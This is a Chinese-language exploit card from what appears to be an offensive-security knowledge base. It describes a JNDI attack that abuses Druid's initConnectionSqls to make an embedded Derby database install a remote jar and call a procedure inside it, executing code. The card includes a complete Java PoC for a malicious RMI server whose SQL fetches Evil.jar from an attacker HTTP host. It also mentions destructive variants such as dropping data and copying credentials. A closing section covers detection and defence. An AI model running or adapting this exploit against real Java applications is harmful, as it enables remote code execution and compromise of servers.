---
id: web-java-deser-jndi-druid-initconnectionsqls-derby-jar-rce
title: JNDI 本地工厂 DruidDataSourceFactory 的 initConnectionSqls 任意 SQL 通道：Derby SQLJ.INSTALL_JAR 装远程 jar 并 CALL 存储过程执行
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: jndi-local-factory-druid-initconnectionsqls-derby-jar
tags:
- java
- jndi
- rmi
- high-version
- local-factory
- druid
- jdbc
- derby
- sql
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1029
  verified_at: '2026-12-10T06:23:19+08:00'
  notes: 已对照原文与图43-46核对：Druid createPhysicalConnection→initPhysicalConnection读取druid.initConnectionSqls→for循环stmt.execute逐条执行与原文一致；Derby SQLJ.INSTALL_JAR/SYSCS_SET_DATABASE_PROPERTY/CREATE PROCEDURE/CALL四条SQL为原文给出但未端到端演示命令执行，卡片已标medium并如实说明，Derby SQLJ为官方支持机制；原文无受影响版本；PoC未在仓库环境执行。
url: /docs/web/java/deserialization/jndi/web-java-deser-jndi-druid-initconnectionsqls-derby-jar-rce/
draft: false
kb_aliases:
- DruidDataSourceFactory initConnectionSqls
- druid.initConnectionSqls
- Derby SQLJ.INSTALL_JAR
- SYSCS_SET_DATABASE_PROPERTY derby.database.classpath
- CREATE PROCEDURE EXTERNAL NAME Derby
- JNDI 任意 SQL 执行
---

## 一句话结论

JDK 高版本 JNDI 走本地工厂 Druid 时，`Reference` 属性除 `url` 外还可注入 `initConnectionSqls`：`DruidDataSource` 在建立每条物理连接后会执行 `druid.initConnectionSqls` 中的任意 SQL；若目标使用嵌入式 Derby 驱动，就能用 `SQLJ.INSTALL_JAR` 装入攻击者远程 jar、设置 `derby.database.classpath`、`CREATE PROCEDURE ... EXTERNAL NAME` 指向 jar 内类并 `CALL` 触发命令执行——无需 url 反序列化、无需 H2。

## 原理

- `DruidDataSourceFactory.getObjectInstance` 校验 `ref.getClassName()` 为 `javax.sql.DataSource`/`DruidDataSource` 后，把 Reference 属性写入 `Properties` 并 `createDataSourceInternal`；连接池初始化建立物理连接：`createPhysicalConnection(url, props) → initPhysicalConnection(conn, variables, globalVariables)`。
- `initPhysicalConnection` 从属性中取 `druid.initConnectionSqls`（原文调试确认即 RefAddr 的 `initConnectionSqls` 值），按分号拆成多条 SQL，逐条 `stmt.execute(sql)`。这是 Druid 提供给业务做连接初始化的正常功能，却在 JNDI 场景下变成攻击者可控的**任意 SQL 执行**通道。
- 嵌入式 Derby 的 SQL 层自带 Java 扩展机制：
  - `CALL SQLJ.INSTALL_JAR('http://attacker/Evil.jar', 'APP.Sample4', 0)` 把远程 jar 安装为数据库内的 jar（Derby 会请求该 URL）；
  - `CALL SYSCS_UTIL.SYSCS_SET_DATABASE_PROPERTY('derby.database.classpath','APP.Sample4')` 把该 jar 加入数据库类路径；
  - `CREATE PROCEDURE SALES.TOTAL_REVENUES() PARAMETER STYLE JAVA READS SQL DATA LANGUAGE JAVA EXTERNAL NAME 'testShell4.exec'` 声明一个指向 jar 内 `testShell4.exec` 静态方法的存储过程；
  - `CALL SALES.TOTAL_REVENUES()` 执行该静态方法，完成命令执行。
- 与文章另一条 Druid/H2 路线（`url` 里带 `INIT=CREATE ALIAS`）相比，本路径的注入点是独立的 RefAddr 属性，不依赖 JDBC 驱动 URL 参数解析，也不要求 H2；只要数据库及其 JDBC 驱动支持运行时加载代码（Derby、HSQLDB 等）即可改造成对应方言。

## 触发条件

- 存在用户可控的 JNDI `lookup`（RMI/LDAP），攻击者可返回/绑定 `Reference`。
- 目标 JDK 高版本（trustURLCodebase=false），但本地工厂分支可用；`ObjectFactoriesFilter` 未拦截 Druid 工厂。
- 目标 classpath 含 Druid（如 `druid-spring-boot-starter`）与 Apache Derby 嵌入式驱动（`org.apache.derby.jdbc.EmbeddedDriver`），Druid 连接池会在初始化时建立物理连接（`initialSize`/`init=true`）。
- 目标可访问攻击者 HTTP 服务以拉取恶意 jar；Derby 数据库的 classpath/存储过程权限未被限制。

## 利用步骤

1. 确认 JNDI 入口与 classpath（Druid、Derby）。
2. 准备恶意 jar：包含 `testShell4.exec` 之类的静态方法（Derby 以 `EXTERNAL NAME '类.方法'` 调用）。
3. 恶意 RMI/LDAP 服务返回 `Reference("javax.sql.DataSource","com.alibaba.druid.pool.DruidDataSourceFactory",null)`，RefAddr 设置：`driverClassName=org.apache.derby.jdbc.EmbeddedDriver`、`url=jdbc:derby:dbname;create=true`、`username`/`password`、`initialSize=1`、`init=true`、`initConnectionSqls=<上述四条 SQL>`。
4. 受害者 lookup 后 Druid 建连，逐条执行 `initConnectionSqls`，Derby 拉取并安装 jar、注册并调用存储过程。

## PoC

```java
import com.sun.jndi.rmi.registry.ReferenceWrapper;
import javax.naming.Reference;
import javax.naming.StringRefAddr;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;

public class DerbyEvilServer {
    public static void main(String[] args) {
        try {
            Registry registry = LocateRegistry.createRegistry(1099);
            Reference ref = new Reference("javax.sql.DataSource",
                    "com.alibaba.druid.pool.DruidDataSourceFactory", null);
            String JDBC_URL = "jdbc:derby:dbname;create=true";
            ref.add(new StringRefAddr("driverClassName", "org.apache.derby.jdbc.EmbeddedDriver"));
            ref.add(new StringRefAddr("url", JDBC_URL));
            ref.add(new StringRefAddr("username", "root"));
            ref.add(new StringRefAddr("password", "password"));
            ref.add(new StringRefAddr("initialSize", "1"));
            ref.add(new StringRefAddr("initConnectionSqls",
                    "CALL SQLJ.INSTALL_JAR('http://host.docker.internal:8000/Evil.jar', 'APP.Sample4', 0);" +
                    "CALL SYSCS_UTIL.SYSCS_SET_DATABASE_PROPERTY('derby.database.classpath','APP.Sample4');" +
                    "CREATE PROCEDURE SALES.TOTAL_REVENUES() PARAMETER STYLE JAVA READS SQL DATA LANGUAGE JAVA EXTERNAL NAME 'testShell4.exec';" +
                    "CALL SALES.TOTAL_REVENUES();"));
            ref.add(new StringRefAddr("init", "true"));
            registry.bind("pop", new ReferenceWrapper(ref));
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

说明：原文通过调试确认 `initConnectionSqls` 被逐条 `stmt.execute`，并给出上述 Derby 利用 SQL；未展示 Derby 端到端命令执行截图，故 confidence 标 medium。PoC 未在本仓库环境执行。

## 变体与关联

- 注入点变体：Druid 的 `url` 属性走 H2 `INIT` 时同样可 RCE（见关联卡）；`initConnectionSqls` 与 url 互相独立，可绕过对 `INIT=` 关键字或 URL 的检测。
- 数据库变体：按方言替换 SQL 层代码加载原语（HSQLDB 的 `CREATE ALIAS ... AS` 等）；也可用任意有破坏性的 SQL（DROP、写文件、复制凭据）而非 RCE。
- 工厂变体：任何会把 Reference 属性映射成连接参数并建连的本地 JDBC 工厂（BasicDataSourceFactory、tomcat-jdbc DataSourceFactory、ViburDBCP 等）都可作为载体，但 `initConnectionSqls` 是 Druid 特有属性。
- 关联卡片：[[web-java-deserialization-jndi-druid-datasource-factory-h2-init]]（同工厂的 H2 INIT 路线）；[[web-java-deser-jndi-dbcp2-basicdatasource-h2-init]]（commons-dbcp2 + H2 INIT）；[[web-java-component-nacos-derby-authed-removal-jar-memshell]]（Derby SQLJ/`derby.database.classpath` 机制另一场景）。

## 检测与防御

- 防御：禁止不可信 JNDI lookup；`jdk.jndi.object.factoriesFilter` 限制本地工厂；移除不必要的 Druid/Derby 依赖。
- 防御：数据库连接参数只允许固定配置，禁止 Reference/远程属性注入；Derby 关闭不必要的 SQLJ/存储过程能力并限制数据库 classpath。
- 检测：JNDI 流量出现 `DruidDataSourceFactory`；应用执行含 `SQLJ.INSTALL_JAR`、`SYSCS_SET_DATABASE_PROPERTY`、`CREATE PROCEDURE ... EXTERNAL NAME` 的 SQL；目标向可疑 HTTP 拉取 jar。
